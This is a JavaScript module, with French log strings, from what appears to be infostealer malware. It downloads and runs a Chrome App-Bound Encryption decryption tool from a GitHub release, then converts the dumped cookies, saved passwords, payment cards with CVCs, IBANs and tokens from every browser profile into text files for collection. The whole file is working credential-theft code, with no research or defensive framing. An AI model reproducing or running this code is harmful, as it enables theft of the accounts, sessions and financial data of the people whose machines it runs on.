import fs from "fs-extra";
import os from "os";
import path from "path";
import AdmZip from "adm-zip";
import { execFile } from "child_process";
import { promisify } from "util";
import { OUT, write, bump, log, safeName } from "./util.js";

const exec = promisify(execFile);
const ZIP = "https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption/releases/download/v0.20.0/chrome-injector-v0.20.0.zip";
const CACHE = path.join(os.tmpdir(), "abe");

async function getExe() {
  await fs.ensureDir(CACHE);
  const exe = path.join(CACHE, "chromelevator_x64.exe");
  const ok = await fs.stat(exe).then((s) => s.size > 500000).catch(() => false);
  if (ok) return exe;
  const r = await fetch(ZIP, { redirect: "follow" });
  if (!r.ok) throw new Error(`dl ${r.status}`);
  const zip = new AdmZip(Buffer.from(await r.arrayBuffer()));
  const entry = zip.getEntries().find((e) => /x64\.exe$/i.test(e.entryName));
  if (!entry) throw new Error("binaire absent");
  await fs.writeFile(exe, entry.getData());
  log("abe: binaire téléchargé");
  return exe;
}

const cookies = (rows) => {
  const l = [];
  for (const c of rows) {
    if (!c.value) continue;
    l.push([c.host, c.host?.startsWith(".") ? "TRUE" : "FALSE", c.path || "/", "TRUE", c.expires || 0, c.name, c.value].join("\t"));
    bump("cookies");
  }
  return l.join("\n");
};

const passwords = (rows) => {
  const l = [];
  for (const p of rows) {
    if (!p.pass && !p.user) continue;
    l.push(`URL: ${p.url}\nUSER: ${p.user}\nPASS: ${p.pass}\n`);
    bump("passwords");
  }
  return l.join("\n");
};

const cards = (rows) => {
  const l = [];
  for (const c of rows) {
    l.push(`${c.name} | ${c.number} | ${c.month}/${c.year} | cvc ${c.cvc || ""}`);
    bump("cards");
  }
  return l.join("\n");
};

export async function abeDump() {
  const done = new Set();
  let exe;
  try {
    exe = await getExe();
  } catch (e) {
    log(`abe: ${e.message}`);
    return done;
  }

  const out = path.join(OUT, ".abe");
  await fs.ensureDir(out);
  try {
    await exec(exe, ["-o", out, "all"], { timeout: 300000, maxBuffer: 1 << 26 });
    log("abe: exécution terminée");
  } catch (e) {
    log(`abe: ${(e.stdout || e.stderr || e.message || "").toString().trim().split("\n").slice(-2).join(" ")}`);
  }

  for (const browser of await fs.readdir(out).catch(() => [])) {
    const bDir = path.join(out, browser);
    if (!(await fs.stat(bDir).catch(() => ({})).then((s) => s.isDirectory?.()))) continue;
    for (const profile of await fs.readdir(bDir).catch(() => [])) {
      const pDir = path.join(bDir, profile);
      const dest = `Principal Data/${safeName(browser)}/${safeName(profile)}`;
      let any = false;

      const map = {
        "cookies.json": ["cookies.txt", cookies],
        "passwords.json": ["passwords.txt", passwords],
        "payments.json": ["cards.txt", cards],
        "iban.json": ["iban.txt", (r) => r.map((x) => `${x.nickname} | ${x.iban}`).join("\n")],
        "tokens.json": ["tokens.txt", (r) => r.map((x) => `${x.service} | ${x.token}`).join("\n")]
      };

      for (const [file, [target, fn]] of Object.entries(map)) {
        const src = path.join(pDir, file);
        if (!fs.existsSync(src)) continue;
        try {
          const rows = JSON.parse(await fs.readFile(src, "utf8"));
          const txt = fn(rows);
          if (txt) {
            await write(`${dest}/${target}`, txt);
            any = true;
          }
        } catch {}
      }
      if (any) {
        done.add(`${browser}/${profile}`);
        log(`abe: ${browser}/${profile}`);
      }
    }
  }
  return done;
}
